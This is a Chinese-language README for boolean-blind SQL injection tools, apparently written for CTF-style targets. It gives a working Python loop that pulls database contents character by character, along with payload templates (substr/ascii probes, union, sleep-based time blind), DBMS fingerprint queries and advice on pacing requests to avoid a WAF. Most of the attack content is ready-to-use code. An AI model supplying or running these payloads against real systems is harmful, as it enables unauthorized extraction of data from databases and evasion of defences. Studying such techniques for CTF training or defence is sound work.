# SQL注入工具详解

本目录包含SQL布尔盲注相关的自动化工具。

## 目录结构

```
sql/
├── boolean_blind_sqli.py      # 标准布尔盲注
└── custom_param_blind_sqli.py # 自定义参数盲注
```

## 布尔盲注原理

布尔盲注是一种SQL注入技术，适用于以下条件：
1. 注入点的响应仅包含真假两种状态
2. 没有直接的数据回显
3. 但可以通过响应差异判断条件正误

**核心思想**: 通过构造SQL条件，根据页面响应判断条件是否成立，逐步提取数据

## boolean_blind_sqli.py

### 功能说明

自动化布尔盲注脚本，用于从数据库中逐步提取数据。

### 使用方法

#### 1. 分析目标

```python
# 首先观察目标的行为
# 假条件返回内容 vs 真条件返回内容
# 找出页面响应中的差异特征
```

#### 2. 配置参数

```python
# URL配置
url = 'http://target/select-waf.php'

# 字符集配置
dic = string.digits + string.ascii_lowercase + '-{}_'
# 可能包含的字符: 0-9, a-z, -, {, }

# 已确定的flag前缀
out = 'flag{'  # 逐步填充
```

#### 3. 配置payload

```python
# 根据目标实际情况修改payload
payload = {'tableName': f"(database())where(condition)like'{out+k}%'"}
# 常见payload格式:
# - '(table)where(column)like'
# - '1=1' (总是真)
# - '1=2' (总是假)
```

#### 4. 识别响应特征

```python
# 识别真假响应的差异
if '$user_count = 1;' in re.text:
    # 条件为真时的特征
```

### 示例

```python
# 示例: 提取数据库名
url = 'http://target/index.php'
dic = string.ascii_lowercase + string.digits + '_{}'
result = ''

for j in range(30):  # 最大长度30
    for k in dic:
        payload = {'id': f"1' and substr(database(),{j+1},1)='{k}'-- "}
        re = requests.post(url, data=payload)
        if '欢迎' in re.text:  # 假设真返回欢迎
            result += k
            print(f"进度: {result}")
            break
```

## custom_param_blind_sqli.py

### 功能说明

自定义参数的布尔盲注脚本，适用于更复杂的注入场景。

### 与标准版的区别

1. **参数自定义**: 可以更灵活地构造payload
2. **条件自定义**: 支持更复杂的判断逻辑
3. **响应处理**: 可以自定义响应解析方式

### 使用方法

#### 1. 分析注入点

```python
# 分析目标URL的参数格式
# 确定哪些参数可以注入
# 测试基础payload是否有效
```

#### 2. 编写判断逻辑

```python
def check(response):
    """自定义响应判断逻辑"""
    if 'error' in response.text:
        return False  # SQL错误，条件为假
    if 'data' in response.text:
        return True   # 有数据返回，条件为真
    return None  # 无法判断
```

#### 3. 构造payload模板

```python
# 使用格式化字符串构造payload
template = "admin' and if({condition},1,0)-- "

# 常用判断条件
# - ascii(substr(table_name,1,1))>100
# - length(database())=8
# - exists(select * from flag)
```

### 常用payload模板

```python
# 字符串提取
"ascii(substr({field},{pos},1))>{char_code}"

# 长度判断
"length({field})={expected_length}"

# 存在性判断
"exists(select * from {table})"

# 联合查询配合布尔
"1=1' union select case when {condition} then 1 else 0 end--"
```

## 盲注优化技巧

### 1. 二分查找加速

```python
def binary_blind(url, condition_func, low=32, high=127):
    """二分查找字符"""
    while low < high:
        mid = (low + high) // 2
        if condition_func(mid):
            high = mid
        else:
            low = mid + 1
    return chr(low)
```

### 2. 批量查询

```python
# 同时查询多个字符
payload = f"(select group_concat(column_name) from information_schema.columns where table_name='users')like'{prefix}%'"
```

### 3. 时间盲注转化

```python
# 当布尔盲注无效时，使用时间盲注
payload = "' and if({condition},sleep(3),0)-- "
```

## 常见数据库判断

```python
# MySQL
"length(database())>0"
"select count(*) from users"

# PostgreSQL
"select version()"
"select current_database()"

# SQL Server
"select @@version"
"select db_name()"

# Oracle
"select user from dual"
"select banner from v$version"
```

## 注意事项

1. **频率控制**: 不要过于频繁地发送请求，可能触发WAF
2. **编码处理**: 注意URL编码，特殊字符需要转义
3. **长度估计**: 先估计数据长度，减少无效查询
4. **错误处理**: 添加超时和重试机制
5. **结果验证**: 提取完成后验证结果的正确性